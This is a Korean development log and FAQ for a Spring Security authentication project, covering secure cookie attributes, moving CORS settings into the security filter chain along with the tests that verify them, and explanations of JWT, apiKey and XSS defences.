![로그인 Set-Cookie 에 Max-Age=31536000·Domain=localhost·Secure·HttpOnly·SameSite=Strict, http://localhost 로 쿠키 인증 200, 127.0.0.1 로는 401-1, 로그아웃 쿠키도 같은 속성, Postman CLI 쿠키 인증 통과](docs/images/curl-cookie-secure-samesite.png)

**코드 읽기 — 131강**
- **쿠키 수명 1년 vs 토큰 수명 20분**. accessToken **쿠키**는 1년 남아 있어도 그 안의 **JWT** 는 20분 뒤 만료됩니다. 만료된 토큰이 오면 필터가 apiKey 쿠키로 재발급합니다(88강).
  쿠키 수명은 "브라우저가 얼마나 오래 들고 있나", 토큰 수명은 "서버가 얼마나 오래 믿어 주나" 입니다.
- **`Secure` 인데 개발 중(http)에 왜 되나?** 브라우저와 curl·Postman 은 `localhost` 를 "안전한 출처" 로 취급해 `Secure` 쿠키도 http 로 주고받습니다(위 ②·⑤에서 확인).
  운영 서버(`http://example.com`)라면 HTTPS 가 아닌 한 쿠키가 아예 가지 않습니다.
- **`SameSite=Strict` 의 대가**: 다른 사이트의 링크를 눌러 우리 사이트로 들어올 때도 첫 요청에는 쿠키가 없습니다(로그인이 안 된 것처럼 보임).
  `Lax` 는 이런 "링크 이동(GET)" 은 허용합니다. API 서버라 그 영향이 작아 강사 코드는 `Strict` 를 씁니다.
- **`MockMvc` 의 함정**: 테스트의 가짜 응답(`MockHttpServletResponse`)은 `Set-Cookie` **문자열**에 `SameSite` 를 쓰지 않습니다. 쿠키 객체(`getAttribute("SameSite")`)로 확인하고,
  실제 톰캣이 `SameSite=Strict` 를 보내는 것은 curl 로 확인했습니다(①).

**진행 중 발견 — UtTest t4 다시**

101 작업 중 전체 테스트를 돌리자, 097 에서 고친 `UtTest` t4 의 ② "`postConstruct()` 를 다시 부르면 이 컨텍스트의 빈과 같은 객체" 가 실패했습니다.
`postConstruct()` 가 넘기는 `AppConfig.objectMapper` **역시 static** 이라, 다시 불러도 나중에 만들어진 컨텍스트의 것이 들어가기 때문입니다.
② 를 "`Ut.json.objectMapper` 와 `AppConfig.getObjectMapper()` 가 같은 객체" 로 바꿨습니다. 이것은 컨텍스트가 몇 개든 항상 참입니다(같은 컨텍스트가 두 칸을 연달아 채우므로).
교훈: **static 칸 두 개를 비교하는 것은 안전하고, static 칸과 "이 테스트의 빈" 을 비교하는 것은 컨텍스트가 여럿이면 깨진다.**

**남은 문제**
- `Domain=localhost` 고정 — `127.0.0.1` 이나 운영 도메인으로 접속하면 쿠키가 붙지 않습니다(③). 실제 서비스라면 설정 파일(`application-prod.yaml`)로 빼야 합니다.

**확인**
- `./gradlew test` — 155개 통과 (테스트 수 변화 없음, 단언 추가)
- bootRun → curl·Postman CLI (위 캡처) — requests 28 · assertions 34 · failed 0

## 102 · CORS 를 시큐리티로, WebMvcConfig 삭제

> 변경분: [`101...102`](https://github.com/zoek1211/auth/compare/101...102) · 강의 132강 · 강사 [`132`](https://github.com/jhs512/p-14181-2/tree/132)

CORS 설정을 스프링 MVC(`WebMvcConfig.addCorsMappings`)에서 시큐리티(`http.cors(...)` + `CorsConfigurationSource` 빈)로 옮기고 `WebMvcConfig` 를 지웁니다.
강의는 "시큐리티 전용 CORS 설정" 이라고만 하지만, 실행해 보니 **101 상태에서 실제로 고장 나 있던 것**을 고치는 변경이었습니다.

**101 에서 재현한 문제** (테스트를 먼저 쓰고 실행 → 실패, curl 로도 확인)

| 요청 (`Origin: http://localhost:3000`) | 101 | 102 |
|---|---|---|
| preflight `OPTIONS /api/v1/posts/1` (PUT 하려고) | **401-1** + JSESSIONID | 200 + `Access-Control-Allow-*` |
| preflight `OPTIONS /api/v1/posts` (공개 API 인데도) | **401-1** | 200 |
| preflight, 허용 안 된 출처 `https://evil.example` | 401-1 | **403** `Invalid CORS request` |
| 본 요청 `GET /api/v1/posts` | 200 + `Access-Control-Allow-Origin` | 같음 |

브라우저는 preflight 가 실패하면 본 요청을 아예 보내지 않습니다. 즉 `localhost:3000` 의 프런트에서는 글 작성(JSON POST)·수정·삭제가 불가능했습니다.
원인: preflight 에는 쿠키·`Authorization` 이 실리지 않습니다. 그런데 MVC 의 CORS 처리는 시큐리티 필터 **뒤**(DispatcherServlet)에 있어서,
시큐리티의 인가 규칙(120강 `/api/*/**` authenticated — `OPTIONS` 는 GET 전용 `permitAll` 에도 안 맞음)이 먼저 401-1 로 막았습니다.

**바꾼 점**
- [`SecurityConfig`](https://github.com/zoek1211/auth/blob/102/src/main/java/com/back/global/security/SecurityConfig.java)
  - `.cors(cors -> cors.configurationSource(corsConfigurationSource()))`
  - `@Bean corsConfigurationSource()` — 출처 `https://cdpn.io`·`http://localhost:3000`, 메서드에 **`OPTIONS` 추가**, `allowCredentials(true)`, 헤더 `*`, `/api/**`
  - 클래스 Javadoc 에 129·132강 줄
- `WebMvcConfig` **삭제** (`global/webMvc` 패키지째)
- [`CorsTest`](https://github.com/zoek1211/auth/blob/102/src/test/java/com/back/global/security/CorsTest.java) (새 파일)
  — t1 허용 출처 preflight 200 + 허용 헤더 / t2 다른 출처 403 / t3 본 요청의 허용 헤더 (t1·t2 는 101 에서 401 로 실패 확인)

**핵심 코드**

```java
// SecurityConfig (102)
http
        // CorsFilter 가 체인 앞쪽에서 preflight 에 직접 응답 → 인가 규칙까지 가지 않는다
        .cors(cors -> cors.configurationSource(corsConfigurationSource()))
        .authorizeHttpRequests(...)
        ...

@Bean
public UrlBasedCorsConfigurationSource corsConfigurationSource() {
    CorsConfiguration configuration = new CorsConfiguration();
    configuration.setAllowedOrigins(List.of("https://cdpn.io", "http://localhost:3000"));
    configuration.setAllowedMethods(List.of("GET", "POST", "PUT", "PATCH", "DELETE", "OPTIONS"));
    configuration.setAllowCredentials(true); // 쿠키 허용 → 출처를 "*" 로 둘 수 없다
    configuration.setAllowedHeaders(List.of("*"));

    UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
    source.registerCorsConfiguration("/api/**", configuration);
    return source;
}
```

**실행 확인**

![101: localhost:3000 의 preflight 가 401-1. 102: 200 + Access-Control-Allow-Origin·Methods·Credentials, 다른 출처는 403 Invalid CORS request](docs/images/curl-cors-security.png)

**코드 읽기 — 132강**
- **CORS 는 브라우저의 규칙**입니다. 서버가 막는 것이 아니라, 서버가 `Access-Control-Allow-*` 헤더로 "이 출처는 괜찮다" 고 알려 주면 브라우저가 응답을 자바스크립트에 넘겨줍니다.
  curl·Postman 은 브라우저가 아니라 CORS 와 무관합니다(그래서 지금까지 테스트·Postman 이 모두 통과했습니다).
- **필터 순서가 핵심**. 시큐리티 체인: `HeaderWriterFilter` → **`CorsFilter`** → `CustomAuthenticationFilter` → … → `AuthorizationFilter`.
  `CorsFilter` 는 preflight 를 보면 허용 여부를 판단해 **바로 응답하고 체인을 끝냅니다**. 그래서 인증·인가 필터를 지나지 않습니다. (098 의 필터 목록에는 `CorsFilter` 가 없었습니다)
- **`allowCredentials(true)` 와 출처 `*` 는 함께 쓸 수 없다**: 쿠키를 실은 요청까지 아무 사이트에나 열어 주면 위험하므로, CORS 규칙상 출처를 정확히 적어야 합니다.
- **`OPTIONS` 를 메서드 목록에 넣은 것**(강사 코드)은 의도를 드러내는 의미가 큽니다. preflight 자체의 허용 여부는 `Access-Control-Request-Method`(실제로 보낼 메서드)로 판단합니다.

**남은 문제**
- 허용 출처가 코드에 고정 — 운영에서는 설정 파일로 빼는 것이 보통입니다(쿠키 `Domain` 과 같은 문제, 101).

**확인**
- `./gradlew test` — 158개 통과 (+3, CorsTest)
- bootRun → curl (위 캡처), Postman CLI — requests 28 · assertions 34 · failed 0

## 103 · 정리: V7 강의 코드와 다른 점

> 변경분: [`102...103`](https://github.com/zoek1211/auth/compare/102...103)

강사 저장소 [`132`](https://github.com/jhs512/p-14181-2/tree/132) 와 이 저장소 [`102`](https://github.com/zoek1211/auth/tree/102) 의 메인 코드를 주석·import 를 빼고 비교했습니다.
**API 계약과 설정은 같습니다.** 오류 JSON(`{"resultCode","msg","data":null}`), 쿠키 속성(`Domain=localhost`·`Secure`·`HttpOnly`·`SameSite=Strict`·`Max-Age` 1년, 삭제는 0),
꺼 둔 시큐리티 기능(`formLogin`·`logout`·`httpBasic`·`sessionManagement`), CORS(`/api/**`, 오리진 `https://cdpn.io`·`http://localhost:3000`, `OPTIONS` 포함, `allowCredentials`),
`Ut.json` 이 `AppConfig` 의 `@PostConstruct` 로 부트의 `ObjectMapper` 를 받는 구조, `Rq` 싱글톤이 일치합니다. V6 까지의 표에 적은 차이 외에 새로 생긴 차이는 아래 표가 전부입니다.

> 태그 번호 주의: 이 저장소 태그(`090`~`103`)는 **커밋 일련번호**, 강사 태그(`123`~`132`)는 **강의 번호**입니다.

| 구분 | 강사 코드 (`123`~`132`) | 이 저장소 (`091`~`102`) |
|---|---|---|
| 125강 커밋 | `125`(필터에 `ObjectMapper`) → `125-2`(정리) 두 커밋 | 092 한 커밋 (`125-2` 가 `125` 의 마무리라 중간 상태를 남길 이유가 없음) |
| 125~127강 테스트 | 없음 | 필터 t10(`data` 키)·t11(따옴표가 든 msg 도 올바른 JSON — 문자열 조립이면 깨짐), `SecurityConfigTest` t18, **`UtTest`**(신규, t1~t5: 직렬화·실패 시 기본값·`Ut` 가 `com.back`·스프링을 import 하지 않음) |
| `Ut.json.toString` 예외 | `catch (Exception e)` | `catch (JacksonException e)` — 직렬화 실패만 기본값으로 바꾸고, 그 밖의 버그(NPE 등)는 숨기지 않음. Jackson 3 의 예외는 unchecked 라 `throws` 도 필요 없음 |
| 127강 실험 | 설명으로만 | `spring.jackson.property-naming-strategy=SNAKE_CASE` 실험: 094 에서는 `Ut.json` 이 설정을 모르고, 095 부터 따름 — **커밋하지 않고** 095 섹션 캡처로 (별도 테스트 컨텍스트가 static 필드를 덮어써서) |
| 테스트와 static 필드 | - | 테스트 컨텍스트가 2개(MockMvc 유무)라 **마지막에 뜬 컨텍스트의 `ObjectMapper`** 가 static 에 남는다 → `UtTest` t4 를 "같은 인스턴스" 가 아니라 "부트 모듈(`JacksonComponentModule`) 등록 + `AppConfig.getObjectMapper()` 와 같음" 으로 (097 섹션 정정 참고) |
| 128강 | 액션에 `@Operation`·`@Transactional(readOnly)` 을 손으로 점검 | **`ActionAnnotationRuleTest`**(신규): `RequestMappingHandlerMapping` 으로 모든 액션을 훑어 ① `@Operation` 필수 ② GET 의 `@Transactional` 은 readOnly. 테스트가 찾은 요약 2개(“가입”, “전체 글 개수”)를 강사 문구에 맞춤 |
| 129강 테스트 | 없음 | `SecurityConfigTest` t19(`/logout` 404)·t20(Basic 헤더 → 우리 401-2, `WWW-Authenticate` 없음)·**t21(`JSESSIONID` 는 여전히 생김 — 남은 문제를 테스트로 고정)** |
| 130강 커밋 | `130`(실패하는 테스트) → `130-2`(`CustomUserDetailsService`) | 099 한 커밋 — 커밋마다 테스트 통과 규칙. 실패(`user not found`)는 실행 캡처로 |
| `CustomUserDetailsService` | `member.getNickname()` | `member.getName()` — 이 저장소의 `Member` 는 처음부터 `name` 필드 (V1 의 기반 코드 차이) |
| 130강 테스트 | - | **`CustomUserDetailsServiceTest`**(신규, t1~t3), `MemberTest` t2(`getAuthorities`) |
| 131강 테스트 | - | `RqTest` t8·회원 t4/t16 에 쿠키 속성 단언. `MockHttpServletResponse` 의 `Set-Cookie` 문자열에는 `SameSite` 가 빠져서(톰캣은 넣음) 그 부분은 실제 서버 curl 로 확인 |
| 132강 테스트 | - | **`CorsTest`**(신규): preflight 200·허용 헤더(t1), 다른 오리진 403 `Invalid CORS request`(t2), 실제 GET 의 `Access-Control-Allow-Origin`(t3). 101 시점엔 preflight 가 401-1 인 것을 먼저 확인 |
| 주석 | 거의 없음 | 강의 번호와 이유 (Principal = 회원 정보의 유일한 출처, `SecurityContextHolder` 는 스레드별, static 필드에 빈 넣기의 함정, `@PostConstruct` 로 의존 방향 뒤집기, 꺼 둔 기능마다 왜 필요 없는지, `@WithUserDetails` 가 `UserDetailsService` 를 부르는 원리, `Secure`·`SameSite`·`Domain`, MVC CORS 가 시큐리티 뒤라 안 되는 이유) |

**계획 체크**: [`tasks/plan-v7.md`](tasks/plan-v7.md) 모두 완료, [`SPEC-V7.md`](SPEC-V7.md) Success Criteria 모두 확인 (push 는 요청 시)

**테스트 수 변화**: 138 (085) → 138 (091) → 140 (092) → 141 (093) → 144 (094) → 145 (095) → 146 (096) → 148 (097) → 151 (098) → 155 (099) → 155 (100) → 155 (101) → **158 (102)**

**Postman CLI**: requests 28 · assertions 34 — 091·101·102 에서 **failed 0**. 응답 모양이 `data: null` 을 더한 것뿐이라 컬렉션은 그대로 통과했고, 101 에서 쿠키만으로 인증하는 요청("내 정보 - 쿠키로 인증")도 `Secure` 쿠키를 그대로 보내 통과

**V7 를 마친 상태**
- 인증: **필터 한 곳**, 결과는 **`SecurityContextHolder` 한 곳**. `Rq` 는 그 Principal(`SecurityUser`)로 `Member` 를 복원해 주는 싱글톤 도우미입니다.
- 인가: URL 단위는 `SecurityConfig` 의 선언, 작성자 확인은 엔티티. 실패 응답은 어디서 나든 같은 RsData JSON(Jackson).
- 테스트: `@WithUserDetails("user1")` 로 로그인 상태를 바로 만들고, 규칙(액션 어노테이션, `Ut` 의 의존성)을 테스트로 지킵니다.
- 브라우저: 쿠키는 `Secure`·`HttpOnly`·`SameSite=Strict`, 다른 오리진 프론트는 시큐리티의 CORS 설정으로 허용합니다.

**남은 문제 (강의 범위 밖)**: 쿠키 `Domain=localhost`·CORS 허용 오리진이 코드에 고정(운영 도메인은 설정 파일·프로필로 분리해야 함),
익명 거절 시 `JSESSIONID` 가 생김(`RequestCache`, t21), `127.0.0.1` 로 접속하면 쿠키가 안 붙음, `@PreAuthorize`·운영 로그 레벨 분리

---

## 자주 헷갈리는 점

**Q. `@Valid` 와 `@Validated` 는 뭐가 다른가요?**
`@Valid` 는 `@RequestBody` 객체 **안의 필드**를 검증합니다. 메서드 **파라미터 자체**(`String apiKey`)에 붙인 제약은
클래스에 `@Validated` 가 있어야 동작합니다. 실패 예외도 다릅니다 → [005 표](#005--username-으로-요청자-식별).

**Q. `@RequestParam` 을 안 붙였는데 왜 `?apiKey=` 가 들어오나요?**
단순 타입(`String`, `int` 등) 파라미터는 애너테이션이 없으면 `@RequestParam(required = false)` 처럼 처리됩니다.
`required = false` 라 값이 없으면 `null` 이 들어오므로, `@NotBlank` 로 직접 막습니다.

**Q. 실패 응답에서 ResponseAspect 는 왜 상태코드를 못 바꾸나요?**
Aspect 는 `joinPoint.proceed()` 가 **값을 반환한 다음**에 상태코드를 설정합니다. 예외가 나면 그 줄까지 오지 않습니다.
그래서 `GlobalExceptionHandler` 에서 `HttpServletResponse` 로 직접 설정합니다.

**Q. apiKey 를 쿼리스트링에 넣어도 안전한가요?**
아니요. URL 은 서버 접근 로그·브라우저 기록·프록시 로그에 남습니다. 그래서 [016](#016--authorization-bearer-헤더)에서
표준 위치인 **`Authorization` 헤더**로 옮겼습니다. 단, 헤더도 **HTTPS 가 아니면** 네트워크에서 그대로 보입니다.

**Q. 헤더 누락 응답이 단계마다 다른데요? (400 기본 오류 → 400-1 → 401-1)**
- 016: `@RequestHeader` 필수 헤더가 없으면 컨트롤러 실행 **전**, 파라미터를 채우는 단계에서 `MissingRequestHeaderException`.
  처리기가 없어서 스프링 기본 오류 응답(dev 에서는 스택트레이스까지)
- 019 (25강): `GlobalExceptionHandler` 가 받아서 `400-1` RsData
- 026 (33강): `@RequestHeader` 대신 `Rq` 가 `req.getHeader()` 로 직접 읽어 `null` 이면 `401-1` — "누군지 모른다"는 뜻이라 401 이 더 맞습니다.
- 031 (37강): 메시지만 `로그인 후 이용해주세요.` 로. 037(51강)부터는 헤더가 없어도 쿠키가 있으면 인증됩니다.

**Q. `Authorization` 헤더를 `authorization` 으로 보내도 되나요?**
됩니다. HTTP 헤더 이름은 **대소문자를 구분하지 않습니다.** `@RequestHeader("Authorization")` 도 대소문자 무관하게 찾습니다.

**Q. `Bearer ` 를 안 붙이고 apiKey 만 보내도 되던데요?**
016~024 에서는 됐습니다. `authorization.replace("Bearer ", "")` 는 접두어가 없으면 아무것도 바꾸지 않기 때문입니다.
026(33강)부터는 `Rq` 가 `startsWith("Bearer ")` 로 형식을 확인해 `401-2` 를 줍니다 (`ApiV1PostControllerTest.t15`).

**Q. 401 과 403 은 어떻게 구분하나요?**
- **401 Unauthorized = 인증 실패**: "너 누구야?" 에 답하지 못함 (헤더 없음, 형식 오류, 없는 키). 다시 로그인하면 해결될 수 있습니다.
- **403 Forbidden = 인가 실패**: 누군지는 알지만 **그 일을 할 권한이 없음** (남의 글 수정). 다시 로그인해도 소용없습니다.
- 헤더 이름이 `Authorization`(인가)인데 담는 건 인증 정보입니다 — HTTP 의 오래된 이름일 뿐이라 헷갈려도 정상입니다.

**Q. 작성자 비교를 왜 `actor.getId() != post.getAuthor().getId()` 처럼 id 로 하나요?**
`post.getAuthor()` 는 `fetch = LAZY` 라서 진짜 `Member` 대신 **Hibernate 프록시**일 수 있습니다. 같은 회원이어도 `==` 가 false 가 될 수 있어요.
프록시도 `getId()` 는 DB 조회 없이 알고 있으므로 id 비교가 안전합니다. (`id` 가 `int` 라 `!=` 로 충분, `Integer` 였다면 `equals`)

**Q. `Rq` 는 요청마다 새로 생긴다는데, 컨트롤러는 하나뿐인데 어떻게 주입되나요?**
025~028 (`@RequestScope`): 컨트롤러(싱글톤)에는 **Rq 프록시**가 주입되고, 프록시가 호출마다 "지금 요청"의 실제 `Rq` 를 찾아 넘겼습니다. → [025](#025--rq-requestscope-빈과-프록시)
029 (35강)부터는 `Rq` 자체가 싱글톤입니다. 대신 `Rq` 안의 `HttpServletRequest`·`HttpServletResponse` 가 "현재 요청"으로 연결되는 프록시라서
`Rq` 가 하나여도 요청끼리 섞이지 않습니다. → [029](#029--rq-를-싱글톤으로-requestscope-제거), [`RqTest`](src/test/java/com/back/global/rq/RqTest.java) t3

**Q. 그럼 `@RequestScope` 는 언제 필요한가요?**
Rq 에 **요청별 값을 필드로 저장**할 때입니다. (예: `getActor()` 결과를 `private Member actor;` 에 캐시) 싱글톤에 그런 필드를 두면 요청 A 의 회원이 요청 B 에 보입니다.
지금 Rq 는 요청을 읽기만 하므로 싱글톤으로 충분합니다. (35강: "request 를 읽기만 함 → 싱글톤 가능, 요청별 값을 필드에 저장함 → @RequestScope")

**Q. 권한 체크를 왜 서비스가 아니라 엔티티에 두나요?**
"이 회원이 이 글을 수정할 수 있나"는 글 하나(작성자)만 보면 답할 수 있는 **글의 규칙**이라서입니다. (36강: 비즈니스 로직을 담을 수 있는 곳 = 서비스, 엔티티)
덕분에 스프링·DB 없이 `new Post(...)` 로 규칙을 테스트할 수 있습니다. → [030](#030--권한-체크를-엔티티로-삭제는-403-2), `PostTest`

**Q. 테스트에서 `RequestContextHolder` 를 비웠는데도 처음엔 "요청 중"이었어요.**
`@SpringBootTest`(웹 환경 MOCK)는 테스트 메서드마다 가짜 요청을 미리 넣어 둡니다(`ServletTestExecutionListener`).
"요청 밖" 동작을 확인하려면 `RequestContextHolder.resetRequestAttributes()` 로 직접 지워야 합니다 (`RqTest.t4`).

**Q. Postman 에서 쿼리스트링 요청이 401 이 아니라 201 로 성공해 버려요.**
두 가지 원인이 있습니다.
- 콜렉션 수준 Bearer 를 **상속**받아 헤더가 같이 붙음(26강) → 그 요청의 Authorization 탭을 **No Auth** 로
- 037(51강) 이후: 로그인 때 받은 **`apiKey` 쿠키**가 Postman 쿠키 저장소에서 자동으로 실려 감(50강) → Cookies 에서 지우거나, Pre-request 에서 `pm.cookies.jar().unset(...)`

**Q. Swagger UI 에서 글 작성이 안 돼요.**
Swagger UI 는 OpenAPI 규칙상 이름이 `Authorization` 인 헤더 파라미터를 보내지 않습니다. 036 까지는 Postman/curl 로 테스트해야 했습니다.
037(51강)부터는 Swagger UI 에서 **로그인을 먼저 실행**하면 브라우저에 HttpOnly 쿠키가 저장되어 이후 요청이 쿠키로 인증됩니다.
044(57강)부터는 오른쪽 위 **Authorize** 에 `user1` 처럼 apiKey 만 넣어도 됩니다. `Bearer user1` 이라고 넣으면 Swagger UI 가 `Bearer ` 를 한 번 더 붙여 401-3 입니다. ([직접 실행해 보기 2](#2-회원가입--로그인으로-apikey-받기-swagger-ui))

**Q. 로그인 응답의 apiKey 를 왜 MemberDto 에 넣지 않았나요?**
MemberDto 는 남에게 보여주는 곳(예: 작성자 정보)에도 쓰이는 "공개용" 모양입니다. 신분증을 거기 넣으면 남의 apiKey 가 새어 나갑니다.
그래서 로그인 응답에서만 `{ item, apiKey }` 로 **따로** 줍니다.

**Q. 서버는 기억력이 없다면서 "로그인 상태"는 어떻게 유지되나요?**
서버는 여전히 아무것도 기억하지 않습니다. **클라이언트가 apiKey 를 저장해 두고 매 요청마다 보내는 것**이 로그인 상태입니다.
Postman 에서는 콜렉션 변수(또는 쿠키 저장소)가, 브라우저에서는 서버가 심은 HttpOnly 쿠키(035~037)가 이 역할을 합니다.
쿠키는 브라우저가 들고 있을 뿐, 서버는 매 요청마다 그 값으로 DB 에서 회원을 다시 찾습니다.
053(75강)부터는 액세스 토큰(JWT)이 있으면 **서명만 확인해서** 누구인지 압니다. 그래도 서버가 기억하는 것은 없습니다 — 기억 대신 시크릿 키로 "우리가 발급한 것"을 확인할 뿐입니다.

**Q. 회원의 apiKey 가 Postman 에 적어둔 것과 다르게 바뀌었어요.**
`db_dev.mv.db` 를 지웠거나, 다른 폴더에서 실행해 다른 DB 파일을 쓰고 있는 경우입니다. 다시 로그인하면(콜렉션의 `회원/로그인`) 자동으로 갱신됩니다.

**Q. 로컬 스토리지 대신 쿠키를 쓰면 XSS 가 완전히 막히나요?**
아니요. **HttpOnly** 쿠키는 자바스크립트로 **읽을 수 없어서** apiKey 를 해커 서버로 **빼 가는 것**은 막습니다.
하지만 심긴 스크립트가 피해자 브라우저 안에서 `fetch` 를 부르면 쿠키가 자동으로 붙으므로, **그 자리에서** 요청을 보낼 수는 있습니다.
XSS 자체를 막는 escape·필터링은 여전히 필요합니다. ([2부 이론](#2부--http-only-쿠키--왜-쿠키인가-4147강))

**Q. 헤더와 쿠키를 둘 다 보내면 어느 쪽으로 인증되나요?**
헤더가 이깁니다. 헤더가 있으면 쿠키는 보지 않고, 헤더 형식이 틀리면 쿠키가 맞아도 `401-2` 입니다. 클라이언트가 헤더를 보냈다면 그게 의도한 인증 정보이기 때문입니다.
(`ApiV1MemberControllerTest` t12·t13)

**Q. 쿠키에 `Path=/` 를 안 주면 어떻게 되나요?**
브라우저는 쿠키를 준 응답의 URL 디렉터리를 경로로 삼습니다. 로그인이 `/api/v1/members/login` 이라 경로가 `/api/v1/members/` 가 되고,
`/api/v1/posts` 요청에는 쿠키가 실리지 않습니다. → [035](#035--로그인-성공-시-apikey-쿠키-rqsetcookie) curl jar 스크린샷

**Q. `req.getCookies()` 에서 NPE 가 나요.**
쿠키가 하나도 없는 요청이면 빈 배열이 아니라 **null** 을 돌려줍니다(서블릿 API). 037 은 `if (cookies != null)`, 038 은
`Optional.ofNullable(req.getCookies()).orElse(new Cookie[0])` 로 처리합니다. (`RqTest.t5`)

**Q. 로컬에서 실행했는데 `Bearer user1` 이 401-3 이에요.**
V3 이하에서 만든 `db_dev.mv.db` 를 쓰고 있는 경우입니다. 샘플 데이터는 회원이 없을 때만 만들어져서 apiKey 가 예전 UUID 로 남습니다. 파일을 지우고 다시 실행하세요. (041)
운영(prod) 프로필로 실행해도 401-3 입니다 — 그게 정상입니다(042).

**Q. static 필드에 `@Autowired` 를 붙였는데 null 이에요.**
스프링은 객체(빈)에 주입합니다. static 필드는 클래스에 붙어 있어서 무시됩니다. **static 이 아닌 세터**(또는 생성자)에서 static 필드에 대입하세요. ([042](#042--appconfig-운영-모드가-아닐-때만))
그리고 static 은 JVM 에 하나라, 테스트에서 컨텍스트를 여러 개 띄우면 마지막 것이 덮어쓴다는 점도 기억하세요.

**Q. 로그아웃 응답에 `Max-Age=0` 이 안 보이고 `Expires=Thu, 01 Jan 1970` 이 있어요.**
같은 뜻입니다. 서버 코드는 `cookie.setMaxAge(0)` 이고, Tomcat 이 이것을 과거 날짜의 `Expires` 로 씁니다. 브라우저는 "이미 만료된 쿠키"로 보고 지웁니다. ([043](#043--로그아웃-쿠키-삭제))

**Q. 로그아웃하면 액세스 토큰도 못 쓰게 되나요?**
브라우저 쿠키에서 지워질 뿐, **토큰 자체는 만료(20분)까지 유효**합니다. JWT 는 서버가 저장하지 않으므로 "이 토큰은 폐기됐다"를 표시할 곳이 없습니다(60강: 폐기 불가).
그래서 수명을 짧게 둡니다. apiKey 도 서버 DB 에서는 그대로라, 따로 저장해 둔 클라이언트는 계속 쓸 수 있습니다.

**Q. JWT 는 누구나 읽을 수 있다면서요? 내용을 바꿔서 보내면요?**
읽을 수는 있지만 **바꾸면 서명이 맞지 않습니다.** 서버는 `헤더.페이로드` 를 자기 시크릿으로 다시 서명해서 세 번째 조각과 비교합니다.
`id: 3` 을 `id: 1` 로 바꾼 토큰은 무효(null)가 되고, 053 부터는 apiKey 로 넘어갑니다. (`AuthTokenServiceTest` t5) 단, 시크릿이 유출되면 누구나 유효한 토큰을 만들 수 있습니다.

**Q. 액세스 토큰이 유효하면 충분할 텐데, 왜 apiKey 를 꼭 같이 보내야 하나요?**
액세스 토큰은 20분이면 만료됩니다. 만료된 뒤에도 다시 로그인하지 않고 계속 쓰려면 apiKey(리프레시 토큰 역할)가 **함께 와 있어야** 합니다.
75강은 그 약속을 "apiKey 없으면 401-1" 로 강제합니다. 유효한 토큰이 있을 때는 apiKey 를 DB 로 확인하지 않습니다. ([053](#053--getactor-accesstoken-우선-apikey-필수))
단, 122강(085)에서 인증이 필터로 모이며 이 강제 검사는 사라졌습니다 — 이제 유효한 토큰만 보내도 200 이고, **만료된 뒤** apiKey 가 없으면 401-3 입니다.
"함께 보내야 오래 쓸 수 있다" 는 이유는 그대로입니다. ([085 계약 변화](#085--rqgetactor-는-필터가-넣은-회원을-꺼내기만-requestscope))

**Q. 액세스 토큰을 도입했는데 SQL 이 줄지 않았어요.**
맞습니다. 75강은 토큰의 `id` 로 `findById` 를 합니다(apiKey SELECT → id SELECT). 강사도 "임시코드"라고 적어 둔 부분이고,
payload 만으로 회원 객체를 만들어 SELECT 를 없애는 것은 V5 의 [057](#057--db-조회-없이-accesstoken-으로-회원-객체-생성)(84강)에서 했습니다 → 유효한 토큰이면 인증 SQL 0회.

**Q. payload 의 `id` 는 `(int)` 로 꺼내지는데 `iat` 는 `ClassCastException` 이 나요.**
jjwt 는 `iat`·`exp` 를 `Long` 으로 돌려줍니다. 숫자 클레임은 `((Number) claims.get("iat")).longValue()` 처럼 `Number` 로 받는 편이 안전합니다.
`id` 는 048 에서 `int` 로 넣었기 때문에 `Integer` 로 돌아옵니다. ([051](#051--시크릿-키만료기간을-설정-파일로))

**Q. 토큰으로 만든 회원(`new Member(id, username, name)`)으로 글을 쓰면 저장이 되나요? 응답의 작성자 이름이 null 이에요.**
저장은 됩니다. 글 테이블에는 작성자의 **id(FK)** 만 들어가므로, id 만 맞으면 JPA 는 그 객체가 DB 에서 온 것인지 따지지 않습니다.
이름이 null 이었던 이유는 claims 에 `name` 이 없었기 때문이고(058 → 059 에서 `name` 추가로 해결),
테스트에서 같은 트랜잭션 안에서 글을 다시 읽으면 영속성 컨텍스트가 **토큰으로 만든 그 객체**를 그대로 돌려줍니다 → `em.flush(); em.clear();` 후에 읽어야 DB 의 진짜 작성자가 나옵니다. ([057](#057--db-조회-없이-accesstoken-으로-회원-객체-생성))

**Q. 토큰에 이름이 들어 있는데, 내 정보는 왜 굳이 DB 를 조회하나요?**
토큰은 발급 시점의 사진입니다. 닉네임을 바꿔도 토큰이 만료(20분)될 때까지 옛 이름이 남습니다. 인증(누구인가)에는 충분하지만,
"내 정보" 처럼 **최신 값**이 중요한 화면은 `findById` 로 읽습니다. ([060](#060--내-정보는-최신성-보장--findbyid), 87강)

**Q. 시큐리티를 넣고 `SecurityConfig` 로 전부 허용했는데도 콘솔에 `Using generated security password` 가 나와요.**
`UserDetailsService` 빈이 없으면 스프링 부트가 **메모리 사용자(user / 랜덤 비밀번호)** 를 자동으로 만들기 때문입니다. 우리 API 는 그 사용자를 쓰지 않으므로 무시해도 됩니다. ([068](#068--스프링-시큐리티-도입--securityconfig-전부-허용-csrf-off-h2-iframe))

**Q. 시큐리티를 넣었더니 H2 콘솔이 빈 화면이에요.**
H2 콘솔은 화면을 `<iframe>` 으로 그립니다. 시큐리티 기본 헤더 `X-Frame-Options: DENY` 가 iframe 을 막으므로 `frameOptions(sameOrigin)` 으로 같은 출처만 허용합니다. ([068](#068--스프링-시큐리티-도입--securityconfig-전부-허용-csrf-off-h2-iframe))

**Q. 업데이트 후 `user1 / 1234` 로그인이 401-1 이에요.**
069 부터 비밀번호를 BCrypt 해시로 저장·비교합니다. 그 전에 만든 `db_dev.mv.db` 에는 평문 `1234` 가 들어 있어 `matches` 가 false 입니다. 파일을 지우고 다시 실행하세요. ([069](#069--비밀번호-암호화-bcrypt-checkpassword))

**Q. 필터에 `Rq` 를 주입했더니 `The dependencies of some of the beans ... form a cycle` 로 서버가 안 떠요.**
필터 → `Rq` → `MemberService` → `PasswordEncoder`(SecurityConfig 의 `@Bean`) → `SecurityConfig` → 필터 로 고리가 생겼습니다.
`PasswordEncoder` 를 아무것도 주입받지 않는 `AppConfig` 로 옮겨 고리를 끊습니다. `allow-circular-references` 는 최후의 수단입니다. ([071](#071--필터가-apikeyaccesstoken-을-읽는다--passwordencoder-를-appconfig-로-순환참조-해결))

**Q. `@RestControllerAdvice` 가 있는데 필터에서 던진 `ServiceException` 은 500 이 돼요.**
